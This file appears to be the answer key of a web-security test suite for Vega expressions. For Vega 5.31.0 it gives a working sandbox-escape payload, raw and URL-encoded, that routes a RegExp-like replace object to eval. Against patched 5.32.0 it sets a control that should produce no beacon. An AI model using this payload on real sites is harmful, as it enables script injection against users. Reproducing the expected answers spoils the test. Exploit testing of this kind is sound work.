# vega_expression

### vega_expression-level1

`[POST] /vega_expression/level1/`

- payload: `{"$schema":"https://vega.github.io/schema/vega/v5.json","signals":[{"name":"a","on":[{"events":"body:mousemove{99999}","update":"replace('fetch(\"/beacon/vega_expression_level1\")',{__proto__:/h/.constructor.prototype,exec:event.view.eval,global:false,flags:''})"}]}]}`
- body: `spec=%7B%22%24schema%22%3A%22https%3A%2F%2Fvega.github.io%2Fschema%2Fvega%2Fv5.json%22%2C%22signals%22%3A%5B%7B%22name%22%3A%22a%22%2C%22on%22%3A%5B%7B%22events%22%3A%22body%3Amousemove%7B99999%7D%22%2C%22update%22%3A%22replace%28%27fetch%28%5C%22%2Fbeacon%2Fvega_expression_level1%5C%22%29%27%2C%7B__proto__%3A%2Fh%2F.constructor.prototype%2Cexec%3Aevent.view.eval%2Cglobal%3Afalse%2Cflags%3A%27%27%7D%29%22%7D%5D%7D%5D%7D`
- context: Vega 5.31.0 evaluates the signal update after the real view is initialized and run; dispatch exactly `document.body.dispatchEvent(new MouseEvent("mousemove",{bubbles:true,clientX:37,clientY:41,view:window}))`, causing the RegExp-like replace object to route through `@@replace`, attacker-controlled `exec`, and `event.view.eval`, which fetches the beacon.

### vega_expression-level2

`[POST] /vega_expression/level2/`

- payload: `no payload — control`
- context: identical byte-for-byte spec and render workflow against vendored Vega 5.32.0; its patched `replace` argument validation rejects the RegExp-like object with `Please pass a string or RegExp argument to replace.`, so `exec`/`event.view.eval` is never reached and no beacon is the correct result.
